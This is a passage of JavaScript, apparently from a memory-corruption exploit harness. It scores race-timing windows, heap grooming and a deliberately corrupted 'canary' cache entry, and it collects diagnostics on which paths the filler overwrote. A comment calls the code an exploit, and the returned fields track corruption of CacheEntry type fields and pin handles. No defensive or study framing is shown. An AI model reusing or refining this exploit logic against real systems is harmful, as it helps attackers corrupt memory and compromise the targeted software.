     * three worker gates compare against the count of the roles that wave launched.
     */
    var expectedWorkers = Number.isSafeInteger(input.expectedWorkers)
        ? input.expectedWorkers : config.WORKER_COUNT;

    var wc = checkWindow({
        reservation: reservationExpected,
        "workers-done": wave.done === expectedWorkers,
        transport: transportOk === expectedWorkers,
        "workers-join": wave.joined === expectedWorkers,
        "protected": protectedDone === config.protectedRoles.length,
        "release-sent": releaseWasSent,
        signal: Number(wave.signalResult) === 0,
        "trig-span": Boolean(trigSpan),
        "shape": overlap.shapeCount === config.OVERLAP_COUNT,
        /* The margin answers "is the guard still in flight when the bottleneck returns". */
        "margin>=300": overlap.receiveMarginUs !== null &&
            overlap.receiveMarginUs >= 300,
        "no-abort": !triggerAborted,
        tails: tailsExpected,
        commit: commitResult === 0,
        read: readResult === 0,
        paths: pathsExpected,
        "pin-shape": pinShapeOk,
        "clear-ok": clearReply.result === 0,
        "pre-ok": preReply.result === 0,
        "heap-restore": restored,
        "pin-cost": pinCostOk,
        "pin-window": !createPinThisWave || pinWindowOk,
        "pin-1st": pinFirstWaveQualified,
        "pre-release": preReleaseUsed !== null &&
            preReleaseUsed >= config.WINDOW_MINIMUM_CACHE_HELD
    });
    return {
        shape: overlap.shapeCount,
        shapeMissing: overlap.shapeMissing.slice(),
        margin: overlap.receiveMarginUs !== null
            ? overlap.receiveMarginUs.toFixed(0) : null,
        /*
         * The unclamped figure and the slot it came from. An unmeasured margin is a measurement
         * hole, and the raw value says which: a minute-long figure means a stale slot, while a
         * small negative one means the tightest guard simply started last.
         */
        marginUsRaw: overlap.marginUsRaw !== undefined
            ? overlap.marginUsRaw : overlap.receiveMarginUs,
        marginSpan: overlap.marginSpan || null,
        marginSlackUs: overlap.receiveMarginUs !== null
            ? overlap.receiveMarginUs - 300 : null,
        preReleaseSlackBytes: preReleaseUsed !== null
            ? preReleaseUsed - config.WINDOW_MINIMUM_CACHE_HELD : null,
        window: wc.ok,
        rejections: wc.rejections,
        sendCodes: sendCodes,
        cacheCounter5: {
            before: group.before ? group.before[5] : null,
            held: group.held ? group.held[5] : null,
            pre: preStats ? preStats[5] : null,
            after: afterStats ? afterStats[5] : null
        },

        /*
         * The full 16-field MemoryReportInfo vectors. Peaks clear on read, so each
         * window describes after the fact what happened inside it.
         *
         * Field map: 0-2 pooled buffer (Commit pressure), 3-4 and 9 buffer manager
         * (content cache), 5 exp heap, 6 and 10 buffer pool, 7-8 patrol read
         * (background activity), 11 async pooled failures.
         */
        counterVector: {
            before: group.before || null,
            held: group.held || null,
            pre: preStats,
            after: afterStats
        },
        w9Probes: {
            pinUs: probeDurationUs(pinSendIndex),
            clearUs: probeDurationUs(clearSendIndex),
            preUs: probeDurationUs(preSendIndex)
        },
        preProbeTiming: preProbeTiming,
        commitResult: commitResult,
        readResult: readResult,
        tailResults: tailResults,
        roleTimings: roleTimings,
        dose: dose,
        canaryType: canaryType,
        canaryResult: canaryResult,
        postCanaryHealth: {
            transport: health.transport,
            result: health.result,
            type: health.type,
            healthy: postCanaryHealthy
        },
        guardSamples: {
            completed: scv,
            earlyHole: sev,
            spacing: ssv
        },
        /*
         * Keyed by the labels of the slots that actually ran, so a borrowed guard slot is
         * reported under its own name instead of being dropped from the diagnostics.
         */
        pathReplyResults: fillerRoles.concat(guardRoles).reduce(function (out, role, index) {
            var results = index < fillerRoles.length ? fillerResults : guardResults;
            var offset = index < fillerRoles.length ? index : index - fillerRoles.length;

            out[config.roleLabels[role]] = results[offset];
            return out;
        }, {}),
        renameInputDiagnostics: renameInputDiagnostics,
        pinDiagnostics: {
            created: createPinThisWave,
            result: pinReply.result,
            moves: pinReply.moves.length,
            copies: pinReply.copies.length,
            persistentBytes: pinPersistentBytes,
            expectedBytes: config.PINNING_ALLOCATION_BYTES,
            priorBytes: pinCostPrior,
            learned: pinCostLearned,
            pending: pinCostPending,
            locked: config.PINNING_COST_LOCKED === true,
            shapeOk: pinShapeOk,
            costOk: pinCostOk,
            windowMeasured: pinWindowMeasured,
            windowOk: pinWindowOk,
            bottleneckWindowMeasured: bottleneckWindowMeasured,
            bottleneckWindowOk: bottleneckWindowOk,
            bottleneckStartOffsetUs: bottleneckStartOffsetUs,
            bottleneckEndMarginUs: bottleneckEndMarginUs,
            startOffsetUs: pinStartOffsetUs,
            endMarginUs: pinEndMarginUs,
            restored: restored
        },
        changedPaths: changedPaths,
        /*
         * The canary is a scratch path this exploit corrupts on purpose, and the filler covers
         * everything between the write base and the copy position, so any CacheEntry type field
         * in that span flips it. A flip is therefore a diagnostic about the span, not a hazard:
         * `blockingPaths` keeps only the paths a wave must leave alone.
         */
        canaryTypeChanged: canaryResult === 0 && canaryType !== 1,
        canaryReadFailed: canaryResult !== 0,
        canaryFlipped: canaryResult !== 0 || canaryType !== 1,
        blockingPaths: changedPaths.filter(function(name) {
            return name !== "canary";
        }),
        preReleaseUsed: preReleaseUsed,
        triggerAborted: triggerAborted,
        triggerResult: triggerResult,
        triggerCanonical: triggerCanonical,
        canaryRedirect: canaryResult === 0 && canaryType === 0 &&
            changedPaths.length === 1 && changedPaths[0] === "canary",
        pinHandle: pinHandle,
        pinFirstWaveQualified: pinFirstWaveQualified
    };
}

function isScheduledWorker(roleIndex) {
    return roleIndex === 0 || (roleIndex >= 2 && roleIndex <= 8) ||
        roleIndex === 10 || roleIndex === 11;
}
